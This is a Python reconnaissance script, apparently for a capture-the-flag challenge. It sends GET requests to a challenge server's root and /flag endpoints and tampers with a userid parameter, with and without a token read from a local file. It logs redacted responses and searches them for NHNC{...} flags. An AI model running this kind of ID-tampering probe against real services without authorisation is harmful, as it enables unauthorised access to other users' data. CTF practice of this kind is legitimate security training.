#!/usr/bin/env python3
import hashlib
import json
import re
import time
import urllib.error
import urllib.parse
import urllib.request
from http.cookiejar import CookieJar
from pathlib import Path


ROOT = Path(__file__).resolve().parent
OUT = ROOT / "source-route-mode-probe"
BASE = "http://chal3.teagod.tech:8001/"
FLAG_RE = re.compile(r"NHNC\{[^}\r\n]{1,200}\}")


def now_tag():
    return time.strftime("%Y%m%d-%H%M%S")


def redact(s):
    if s is None:
        return s
    return re.sub(r"([A-Za-z0-9_-]{20,})", lambda m: f"<redacted:{len(m.group(1))}>", str(s))


def token():
    for p in [Path("/work/.token"), Path(".token")]:
        try:
            v = p.read_text().strip()
        except Exception:
            continue
        if 20 <= len(v) <= 300:
            return str(p), v
    return None, None


class Client:
    def __init__(self):
        self.jar = CookieJar()
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.jar))

    def get(self, path, label, auth=None):
        url = urllib.parse.urljoin(BASE, path)
        headers = {"User-Agent": "codex-cucumber-source-route-mode/08", "Accept": "application/json,text/html,*/*"}
        if auth:
            headers["Authorization"] = f"Token {auth}"
        req = urllib.request.Request(url, headers=headers, method="GET")
        started = time.time()
        try:
            resp = self.opener.open(req, timeout=7)
            raw = resp.read()
            status = resp.status
            hdrs = dict(resp.headers.items())
        except urllib.error.HTTPError as e:
            raw = e.read()
            status = e.code
            hdrs = dict(e.headers.items())
        except Exception as e:
            return {"label": label, "url": url, "error": repr(e), "elapsed_ms": round((time.time() - started) * 1000, 2)}
        text = raw.decode("utf-8", "replace")
        return {
            "label": label,
            "url": url,
            "status": status,
            "elapsed_ms": round((time.time() - started) * 1000, 2),
            "headers": {k: redact(v) if k.lower() in {"set-cookie", "authorization"} else v for k, v in hdrs.items()},
            "body_len": len(raw),
            "body_sha256": hashlib.sha256(raw).hexdigest(),
            "preview": redact(text[:500]),
            "flag_hits": FLAG_RE.findall(text),
        }


def main():
    OUT.mkdir(parents=True, exist_ok=True)
    source, tok = token()
    client = Client()
    entries = []
    paths = [
        ("/", "root-noauth"),
        ("/flag", "flag-noauth"),
        ("/flag?userid=3", "flag-userid-3-noauth"),
        ("/flag?userid=1", "flag-userid-1-noauth"),
    ]
    for path, label in paths:
        entries.append(client.get(path, label))
    if tok:
        for path, label in paths:
            item = client.get(path, label.replace("noauth", "ctfd-token-auth"), auth=tok)
            item["token_source"] = f"{source} <redacted:{len(tok)}>"
            entries.append(item)
    summary = {
        "started_at": time.strftime("%Y-%m-%dT%H:%M:%S%z"),
        "entries": entries,
    }
    out = OUT / f"summary-{now_tag()}.json"
    out.write_text(json.dumps(summary, indent=2, ensure_ascii=False))
    print(json.dumps({"summary": str(out.relative_to(ROOT)), "entries": entries}, indent=2, ensure_ascii=False))


if __name__ == "__main__":
    main()
